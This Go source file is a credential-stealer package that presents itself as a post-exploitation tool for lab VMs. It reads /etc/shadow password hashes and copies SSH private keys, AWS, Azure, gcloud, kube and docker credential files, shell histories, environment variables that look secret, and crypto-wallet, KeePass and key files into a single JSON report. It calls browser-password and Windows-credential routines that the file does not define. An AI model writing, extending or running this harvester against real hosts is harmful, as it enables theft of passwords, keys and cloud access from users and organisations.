// Package stealer harvests credentials and secrets from the local host for
// Atomic-Lab post-exploitation tasks: shadow hashes, SSH private keys, cloud
// credential files, shell histories, tokens in environment variables, saved
// browser passwords and wallet/key material. Lab VMs only.
package stealer

import (
	"context"
	"io/fs"
	"os"
	"path/filepath"
	"regexp"
	"runtime"
	"strings"
	"time"
)

// Options controls what Harvest collects. Zero values select safe defaults.
type Options struct {
	Home           string
	Root           string
	LocalAppData   string
	AppData        string
	ExtraDirs      []string
	Env            []string
	IncludeEnv     bool
	DisableBrowser bool
	MaxFileSize    int64
	MaxTotalBytes  int64
	MaxFiles       int
	MaxDepth       int
}

// Finding is one harvested secret.
type Finding struct {
	Category string `json:"category"`
	Source   string `json:"source"`
	Name     string `json:"name,omitempty"`
	Username string `json:"username,omitempty"`
	URL      string `json:"url,omitempty"`
	Secret   string `json:"secret,omitempty"`
	Data     []byte `json:"data,omitempty"`
	Note     string `json:"note,omitempty"`
}

// Report is the complete harvest output (JSON-serializable; []byte is base64).
type Report struct {
	CollectedAt time.Time      `json:"collected_at"`
	Hostname    string         `json:"hostname"`
	User        string         `json:"user"`
	OS          string         `json:"os"`
	Findings    []Finding      `json:"findings"`
	Stats       map[string]int `json:"stats"`
	Errors      []string       `json:"errors,omitempty"`
	Truncated   bool           `json:"truncated,omitempty"`
}

type harvester struct {
	opts     Options
	rep      *Report
	total    int64
	errCount int
}

func (h *harvester) add(f Finding) {
	if len(h.rep.Findings) >= h.opts.MaxFiles {
		h.rep.Truncated = true
		return
	}
	n := int64(len(f.Data) + len(f.Secret) + len(f.Username) + len(f.URL))
	if h.total+n > h.opts.MaxTotalBytes {
		h.rep.Truncated = true
		return
	}
	h.total += n
	h.rep.Findings = append(h.rep.Findings, f)
	h.rep.Stats[f.Category]++
}

func (h *harvester) addErr(msg string) {
	if h.errCount >= 24 {
		return
	}
	h.errCount++
	h.rep.Errors = append(h.rep.Errors, msg)
}

// addFile reads path (bounded) and records it as a finding.
func (h *harvester) addFile(category, path, name string) {
	fi, err := os.Stat(path)
	if err != nil {
		return
	}
	if !fi.Mode().IsRegular() {
		return
	}
	if fi.Size() == 0 || fi.Size() > h.opts.MaxFileSize {
		if fi.Size() > h.opts.MaxFileSize {
			h.rep.Truncated = true
		}
		return
	}
	data, err := os.ReadFile(path)
	if err != nil {
		h.addErr("read " + path + ": " + err.Error())
		return
	}
	h.add(Finding{Category: category, Source: path, Name: name, Data: data})
}

func (h *harvester) resolve(path string) string {
	if h.opts.Root == "" {
		return path
	}
	return filepath.Join(h.opts.Root, path)
}

func defaultOptions(o Options) Options {
	if o.Home == "" {
		o.Home, _ = os.UserHomeDir()
	}
	if o.LocalAppData == "" {
		o.LocalAppData = os.Getenv("LOCALAPPDATA")
	}
	if o.AppData == "" {
		o.AppData = os.Getenv("APPDATA")
	}
	if o.MaxFileSize <= 0 {
		o.MaxFileSize = 512 << 10
	}
	if o.MaxTotalBytes <= 0 {
		o.MaxTotalBytes = 8 << 20
	}
	if o.MaxFiles <= 0 {
		o.MaxFiles = 2000
	}
	if o.MaxDepth <= 0 {
		o.MaxDepth = 8
	}
	return o
}

var sensitiveEnvName = regexp.MustCompile(`(?i)(pass(word|wd|phrase)?|secret|token|api[_-]?key|access[_-]?key|private[_-]?key|credential|auth|cookie|session|aws_|openai|anthropic|github|gitlab|npm_|docker_|kube|vault|database_url|redis_url|dsn|bearer)`)

// Harvest collects secrets from the configured host view.
func Harvest(ctx context.Context, opts Options) *Report {
	opts = defaultOptions(opts)
	host, _ := os.Hostname()
	user := os.Getenv("USER")
	if user == "" {
		user = os.Getenv("USERNAME")
	}
	h := &harvester{opts: opts, rep: &Report{CollectedAt: time.Now(), Hostname: host, User: user, OS: runtime.GOOS + "/" + runtime.GOARCH, Findings: []Finding{}, Stats: map[string]int{}}}

	h.harvestSystemAccounts(ctx)
	h.harvestSSH(ctx)
	h.harvestKnownFiles(ctx)
	h.harvestHistories(ctx)
	h.harvestEnv(ctx)
	if !opts.DisableBrowser {
		h.harvestBrowsers(ctx)
	}
	h.harvestExtraDirs(ctx)
	if runtime.GOOS == "windows" && opts.Root == "" {
		h.harvestWindowsCredentials(ctx)
	}
	return h.rep
}

func (h *harvester) harvestSystemAccounts(ctx context.Context) {
	if ctx.Err() != nil {
		return
	}
	passwdPath := h.resolve("/etc/passwd")
	if data, err := os.ReadFile(passwdPath); err == nil {
		for _, line := range strings.Split(string(data), "\n") {
			line = strings.TrimSpace(line)
			if line == "" || strings.HasPrefix(line, "#") {
				continue
			}
			parts := strings.Split(line, ":")
			if len(parts) < 7 {
				continue
			}
			h.add(Finding{Category: "system_account", Source: passwdPath, Name: parts[0], Username: parts[0], Secret: line, Note: "uid=" + parts[2] + " shell=" + parts[6]})
		}
	}
	shadowPath := h.resolve("/etc/shadow")
	if data, err := os.ReadFile(shadowPath); err == nil {
		for _, line := range strings.Split(string(data), "\n") {
			line = strings.TrimSpace(line)
			if line == "" || strings.HasPrefix(line, "#") {
				continue
			}
			parts := strings.Split(line, ":")
			if len(parts) < 2 || parts[1] == "" {
				continue
			}
			// Keep the hash; drop the timing fields.
			h.add(Finding{Category: "shadow_hash", Source: shadowPath, Name: parts[0], Username: parts[0], Secret: parts[1]})
		}
	}
}

func isPrivateKeyName(name string) bool {
	lower := strings.ToLower(name)
	if strings.HasSuffix(lower, ".pub") || strings.HasSuffix(lower, ".ppk.pub") {
		return false
	}
	if lower == "authorized_keys" || lower == "known_hosts" || lower == "config" {
		return false
	}
	if strings.HasPrefix(lower, "id_") && !strings.HasSuffix(lower, ".pub") {
		return true
	}
	for _, ext := range []string{".pem", ".key", ".ppk", ".p12", ".pfx"} {
		if strings.HasSuffix(lower, ext) {
			return true
		}
	}
	return false
}

func (h *harvester) harvestSSH(ctx context.Context) {
	dirs := []string{}
	if h.opts.Home != "" {
		dirs = append(dirs, filepath.Join(h.opts.Home, ".ssh"))
	}
	if h.opts.Root == "" && runtime.GOOS != "windows" {
		if rh := h.resolve("/root/.ssh"); rh != filepath.Join(h.opts.Home, ".ssh") {
			dirs = append(dirs, rh)
		}
	}
	for _, dir := range dirs {
		entries, err := os.ReadDir(dir)
		if err != nil {
			continue
		}
		for _, e := range entries {
			if ctx.Err() != nil {
				return
			}
			if e.IsDir() || !isPrivateKeyName(e.Name()) {
				continue
			}
			p := filepath.Join(dir, e.Name())
			fi, err := e.Info()
			if err != nil || fi.Size() > h.opts.MaxFileSize {
				continue
			}
			data, err := os.ReadFile(p)
			if err != nil {
				h.addErr("read " + p + ": " + err.Error())
				continue
			}
			h.add(Finding{Category: "ssh_private_key", Source: p, Name: e.Name(), Data: data})
		}
	}
}

var knownCredentialFiles = []string{
	".aws/credentials", ".aws/config", ".azure/accessTokens.json", ".azure/msal_token_cache.json",
	".config/gcloud/credentials.db", ".config/gcloud/access_tokens.db",
	".config/gcloud/application_default_credentials.json", ".kube/config",
	".docker/config.json", ".npmrc", ".pypirc", ".netrc", ".git-credentials", ".pgpass",
	".my.cnf", ".config/gh/hosts.yml", ".config/hub", ".config/containers/auth.json",
	".config/git/credentials", ".config/rediscli/history",
}

func (h *harvester) harvestKnownFiles(ctx context.Context) {
	if h.opts.Home == "" {
		return
	}
	for _, rel := range knownCredentialFiles {
		if ctx.Err() != nil {
			return
		}
		p := filepath.Join(h.opts.Home, filepath.FromSlash(rel))
		if fi, err := os.Stat(p); err == nil && fi.Mode().IsRegular() {
			cat := "credential_file"
			if strings.Contains(rel, "aws") || strings.Contains(rel, "azure") || strings.Contains(rel, "gcloud") || strings.Contains(rel, "kube") || strings.Contains(rel, "docker") {
				cat = "cloud_credential"
			}
			h.addFile(cat, p, rel)
		}
	}
}

var historyFiles = []string{
	".bash_history", ".zsh_history", ".python_history", ".mysql_history", ".psql_history",
	".rediscli_history", ".viminfo", ".lesshst", ".config/fish/fish_history",
	".local/share/fish/fish_history", ".irb_history", ".node_repl_history",
}

func (h *harvester) harvestHistories(ctx context.Context) {
	if h.opts.Home != "" {
		for _, rel := range historyFiles {
			h.addFile("shell_history", filepath.Join(h.opts.Home, filepath.FromSlash(rel)), rel)
		}
	}
	if h.opts.AppData != "" {
		ps := filepath.Join(h.opts.AppData, "Microsoft", "Windows", "PowerShell", "PSReadLine", "ConsoleHost_history.txt")
		h.addFile("shell_history", ps, "ConsoleHost_history.txt")
	}
	if h.opts.Root == "" && runtime.GOOS != "windows" && h.opts.Home != "/root" {
		for _, rel := range []string{".bash_history", ".zsh_history", ".mysql_history"} {
			h.addFile("shell_history", filepath.Join("/root", rel), "/root/"+rel)
		}
	}
}

func (h *harvester) harvestEnv(ctx context.Context) {
	if !h.opts.IncludeEnv {
		return
	}
	env := h.opts.Env
	if env == nil {
		env = os.Environ()
	}
	for _, kv := range env {
		idx := strings.IndexByte(kv, '=')
		if idx <= 0 {
			continue
		}
		name, value := kv[:idx], kv[idx+1:]
		if len(value) < 4 || !sensitiveEnvName.MatchString(name) {
			continue
		}
		h.add(Finding{Category: "environment_variable", Source: "env", Name: name, Secret: value})
	}
}

// interestingBase reports whether a filename looks like key/credential/wallet
// material when scanning operator-supplied directories.
func interestingBase(name string) (category string, ok bool) {
	lower := strings.ToLower(name)
	switch {
	case lower == "wallet.dat" || strings.HasSuffix(lower, ".wallet") || strings.HasPrefix(lower, "utc--") || lower == "keystore" || strings.HasSuffix(lower, ".keystore"):
		return "wallet_file", true
	case strings.HasSuffix(lower, ".kdbx") || strings.HasSuffix(lower, ".kdb") || strings.HasSuffix(lower, ".ovpn"):
		return "vault_or_vpn", true
	case strings.HasSuffix(lower, ".pem") || strings.HasSuffix(lower, ".key") || strings.HasSuffix(lower, ".ppk") || strings.HasSuffix(lower, ".p12") || strings.HasSuffix(lower, ".pfx") || strings.HasSuffix(lower, ".jks"):
		return "private_key_file", true
	case lower == "id_rsa" || lower == "id_ed25519" || lower == "id_ecdsa" || lower == "id_dsa":
		return "ssh_private_key", true
	case lower == ".env" || lower == "credentials" || lower == ".git-credentials" || lower == ".netrc" || lower == ".pgpass" || lower == ".npmrc" || lower == ".pypirc" || lower == "secrets" || lower == "secrets.json" || lower == "token" || lower == "tokens":
		return "credential_file", true
	case strings.HasSuffix(lower, ".sqlite") || strings.HasSuffix(lower, ".db"):
		// Only database files whose name suggests secrets/credentials.
		for _, needle := range []string{"credential", "login", "password", "secret", "token", "auth", "cookie"} {
			if strings.Contains(lower, needle) {
				return "credential_database", true
			}
		}
	}
	return "", false
}

var skipScanDirs = map[string]bool{".git": true, "node_modules": true, "cache": true, "code cache": true, "gpucache": true, "cache_data": true, "service worker": true}

func (h *harvester) harvestExtraDirs(ctx context.Context) {
	for _, dir := range h.opts.ExtraDirs {
		if dir == "" {
			continue
		}
		root := filepath.Clean(dir)
		_ = filepath.WalkDir(root, func(p string, d fs.DirEntry, err error) error {
			if ctx.Err() != nil {
				return filepath.SkipAll
			}
			if err != nil {
				return nil
			}
			rel, rerr := filepath.Rel(root, p)
			if rerr != nil {
				return nil
			}
			depth := strings.Count(filepath.ToSlash(rel), "/")
			if d.IsDir() {
				if p != root && (skipScanDirs[strings.ToLower(d.Name())] || depth >= h.opts.MaxDepth) {
					return filepath.SkipDir
				}
				return nil
			}
			if !d.Type().IsRegular() {
				return nil
			}
			if cat, ok := interestingBase(d.Name()); ok {
				h.addFile(cat, p, d.Name())
			}
			return nil
		})
	}
}

// RedactSecrets returns a copy of the JSON-ish report summary with secret
// values replaced, used only for logs.
func (r *Report) Summary() map[string]any {
	return map[string]any{
		"collected_at": r.CollectedAt, "hostname": r.Hostname, "user": r.User, "os": r.OS,
		"findings": len(r.Findings), "stats": r.Stats, "truncated": r.Truncated,
	}
}
